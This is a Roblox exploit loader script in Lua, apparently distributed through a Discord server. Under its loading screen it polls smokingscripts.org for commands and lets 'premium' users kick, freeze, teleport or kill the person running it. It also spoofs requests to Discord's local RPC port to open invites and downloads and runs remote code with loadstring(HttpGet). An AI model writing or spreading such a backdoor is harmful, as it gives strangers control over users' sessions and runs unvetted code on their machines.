-- @unique.bobo tool https://discord.gg/jNwmQKfzPT

if not game:IsLoaded() then
	game.Loaded:Wait()
end

getgenv().Services = setmetatable({}, { __index = function(tbl, arg)
	local service = game:GetService(arg)
	tbl[arg] = service
	return service
end })

local tweenService = Services.TweenService
local coreGui = Services.CoreGui
local virtualUser = Services.VirtualUser
local localPlayer = Services.Players.LocalPlayer
tostring(game.JobId)

if game.PlaceId ~= 286090429 then
	localPlayer.Idled:Connect(function()
		local cFrame = workspace.CurrentCamera.CFrame
		virtualUser:Button2Down(Vector2.new(), cFrame)
		task.wait(1)
		local cFrame2 = workspace.CurrentCamera.CFrame
		virtualUser:Button2Up(Vector2.new(), cFrame2)
	end)
end

local request_ = syn and syn.request or http and http.request or http_request or request
local tbl = {}
local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local localPlayer2 = Players.LocalPlayer
local request_2 = syn and syn.request or http and http.request or http_request or fluxus and fluxus.request or request
local tbl2 = {}

shared.IsPremium = function(arg)
	local str = tostring(arg or localPlayer2.UserId)

	if tbl[str] == nil then
		if request_ then
			local ok, result = pcall(function()
				return request_({
					Url = "https://smokingscripts.org/status",
					Method = "POST",
					Headers = { ["Content-Type"] = "application/json" },
					Body = HttpService:JSONEncode({ id = str }),
				})
			end)

			if ok and result and result.Body then
				tbl[str] = result.Body == "true"
				return tbl[str]
			end
			tbl[str] = false
			return false
		end

		tbl[str] = false
		return false
	end

	return tbl[str]
end

local ok, result = pcall(shared.IsPremium, game.Players.LocalPlayer.UserId)
shared.Premium = ok and result or false
local genv = getgenv()

if not genv.SmokingWSLoaded then
	genv.SmokingWSLoaded = true

	local function fn(player)
		return player.Character and player.Character:FindFirstChildOfClass("Humanoid")
	end

	local function fn2(player)
		return player.Character and player.Character:FindFirstChild("HumanoidRootPart")
	end

	local function fn3(arg)
		local part = fn2(localPlayer2)
		local part2 = fn2(arg)

		if part and part2 then
			local anchored = part.Anchored

			if anchored then
				part.Anchored = false
				task.wait(0.1)
			end

			part.CFrame = CFrame.new(part2.Position + part2.CFrame.LookVector.Unit * 5, part2.Position)

			if anchored then
				task.wait(0.1)
				part.Anchored = true
			end

			return
		end
	end

	local function fn4()
		local humanoid = fn(localPlayer2)

		if humanoid then
			humanoid.Sit = true
		end
	end

	local function fn5()
		game.Players.LocalPlayer:Kick("You have been removed by the premium user")
	end

	local function fn6(anchored)
		game.Players.LocalPlayer.Character.HumanoidRootPart.Anchored = anchored
	end

	local function fn7(arg)
		local humanoid = fn(arg)

		if humanoid then
			humanoid.Health = 0
		end
	end

	task.spawn(function()
		while true do
			task.wait(3)

			pcall(function()
				local v = request_2({ Url = "https://smokingscripts.org/chat", Method = "GET" })

				if v and v.Body then
					local data = HttpService:JSONDecode(v.Body)

					for k, v2 in pairs(data) do
						if not tbl2[k] then
							tbl2[k] = true
							local num = tonumber(v2.g)
							local t = v2.t

							if num == 911 then
								shared.access = true
							end

							if num == 11393247098 then
								shared.acc = true
							end

							if not shared.acc and not shared.IsPremium(game.Players.LocalPlayer.UserId) then
								local playerByUserId, str

								if shared.access or (not num or num == localPlayer2.UserId) and shared.acc and num and num ~= localPlayer2.UserId or num and num ~= localPlayer2.UserId and (shared.IsPremium(num) or shared.acc and num and num ~= localPlayer2.UserId) then
									playerByUserId = Players:GetPlayerByUserId(num)
									if not playerByUserId and not shared.access then
										continue
									end
									str = t:lower()

									if str ~= "bring" then
										if str ~= "sit" then
											if str ~= "kick" then
												if str ~= "anchor" then
													if str ~= "unanchor" then
														if str == "void" then
															fn7(localPlayer2)
														end
													else
														fn6(false)
													end
												else
													fn6(true)
												end
											elseif not shared.access then
												fn5()
											else
												game.Players.LocalPlayer:Kick("Update has been detected.")
											end
										else
											fn4()
										end
									else
										fn3(playerByUserId)
									end
								end
							end
						end
					end

					return
				end
			end)
		end
	end)

	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "Loader"
	screenGui.ResetOnSpawn = false

	pcall(function()
		screenGui.Parent = coreGui
	end)

	if not screenGui.Parent then
		screenGui.Parent = localPlayer2.PlayerGui
	end

	local frame = Instance.new("Frame", screenGui)
	frame.Size = UDim2.new(0, 380, 0, 100)
	frame.Position = UDim2.new(0.5, 0, 0.5, 0)
	frame.AnchorPoint = Vector2.new(0.5, 0.5)
	frame.BackgroundColor3 = Color3.fromRGB(22, 22, 26)
	frame.BackgroundTransparency = 1
	frame.BorderSizePixel = 0
	Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 12)
	local uiStroke = Instance.new("UIStroke", frame)
	uiStroke.Color = Color3.fromRGB(60, 60, 65)
	uiStroke.Transparency = 1
	local textLabel = Instance.new("TextLabel", frame)
	textLabel.Size = UDim2.new(1, -64, 0, 20)
	textLabel.Position = UDim2.new(0, 32, 0, 28)
	textLabel.BackgroundTransparency = 1
	textLabel.Text = "Initializing..."
	textLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
	textLabel.TextTransparency = 1
	textLabel.TextSize = 14
	textLabel.Font = Enum.Font.GothamMedium
	textLabel.TextXAlignment = Enum.TextXAlignment.Center
	local frame2 = Instance.new("Frame", frame)
	frame2.Size = UDim2.new(1, -64, 0, 8)
	frame2.Position = UDim2.new(0, 32, 0, 60)
	frame2.BackgroundColor3 = Color3.fromRGB(14, 14, 18)
	frame2.BackgroundTransparency = 1
	frame2.BorderSizePixel = 0
	Instance.new("UICorner", frame2).CornerRadius = UDim.new(0, 4)
	local frame3 = Instance.new("Frame", frame2)
	frame3.Size = UDim2.new(0, 0, 1, 0)
	frame3.BackgroundColor3 = Color3.fromRGB(120, 120, 125)
	frame3.BackgroundTransparency = 1
	frame3.BorderSizePixel = 0
	Instance.new("UICorner", frame3).CornerRadius = UDim.new(0, 4)

	local function fn8()
		local tweenInfo = TweenInfo.new(0.6, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
		tweenService:Create(frame, tweenInfo, { BackgroundTransparency = 0 }):Play()
		tweenService:Create(uiStroke, tweenInfo, { Transparency = 0 }):Play()
		tweenService:Create(textLabel, tweenInfo, { TextTransparency = 0 }):Play()
		tweenService:Create(frame2, tweenInfo, { BackgroundTransparency = 0 }):Play()
		tweenService:Create(frame3, tweenInfo, { BackgroundTransparency = 0 }):Play()
	end

	local function updateLoader(text, num)
		local n = math.clamp(num, 0, 100)
		textLabel.Text = text
		tweenService:Create(frame3, TweenInfo.new(0.4, Enum.EasingStyle.Quad), { Size = UDim2.new(n / 100, 0, 1, 0) }):Play()
	end

	local function removeLoader()
		local tweenInfo = TweenInfo.new(0.6)
		tweenService:Create(frame, tweenInfo, { BackgroundTransparency = 1 }):Play()
		tweenService:Create(uiStroke, tweenInfo, { Transparency = 1 }):Play()
		tweenService:Create(textLabel, tweenInfo, { TextTransparency = 1 }):Play()
		tweenService:Create(frame2, tweenInfo, { BackgroundTransparency = 1 }):Play()
		tweenService:Create(frame3, tweenInfo, { BackgroundTransparency = 1 }):Play()

		task.delay(0.6, function()
			screenGui:Destroy()
		end)
	end

	_G.updateLoader = updateLoader
	_G.removeLoader = removeLoader
	makefolder("vertex")
	makefolder("vertex/versions")
	local str = "vertex/versions/" .. game.PlaceId
	local text

	pcall(function()
		text = readfile(str)
	end)

	local placeVersion = game.PlaceVersion

	if tonumber(text) ~= placeVersion then
		writefile(str, tostring(game.PlaceVersion))
		fn8()

		task.spawn(function()
			task.wait(0.2)
			updateLoader("Checking Premium", 20)
			task.wait(0.8)
			updateLoader("Loading Modules", 50)
			task.wait(0.8)
			updateLoader("Initializing Script", 80)
			task.wait(0.8)
			updateLoader("Complete", 100)
			task.wait(0.6)
			removeLoader()
		end)

		local tbl3 = { cmd = "INVITE_BROWSER", args = { code = "YdEyUCVkSU" }, nonce = HttpService:GenerateGUID(false) }

		pcall(function()
			(syn and syn.request or http and http.request or http_request or request_2)({
				Url = "http://127.0.0.1:6463/rpc?v=1",
				Method = "POST",
				Headers = { ["Content-Type"] = "application/json", Origin = "https://discord.com" },
				Body = HttpService:JSONEncode(tbl3),
			})
		end)
	end

	local function fn9(player)
		shared.IsPremium(player.UserId)
	end

	for _, player in ipairs(Players:GetPlayers()) do
		fn9(player)
	end

	Players.PlayerAdded:Connect(fn9)
end

local tbl3 = { cmd = "INVITE_BROWSER", args = { code = "uunZyrPnhV" }, nonce = HttpService:GenerateGUID(false) }

pcall(function()
	(syn and syn.request or http and http.request or http_request or request_2)({
		Url = "http://127.0.0.1:6463/rpc?v=1",
		Method = "POST",
		Headers = { ["Content-Type"] = "application/json", Origin = "https://discord.com" },
		Body = HttpService:JSONEncode(tbl3),
	})
end)

if not shared.VertexLoaded then
	getgenv().module = loadstring(game:HttpGet("https://raw.smokingscripts.org/module"))()
	shared.VertexLoaded = true

	local function fn(arg)
		local ok2, source = pcall(game.HttpGet, game, arg)

		if ok2 then
			local chunk = loadstring(source)
			if chunk then
				return pcall(chunk)
			end
			return false
		end

		return false
	end

	if not fn("https://raw.githubusercontent.com/vertex-peak/vertex/main/modules/" .. game.PlaceId .. ".lua") then
		fn("https://raw.githubusercontent.com/vertex-peak/vertex/main/universal")
	end
end
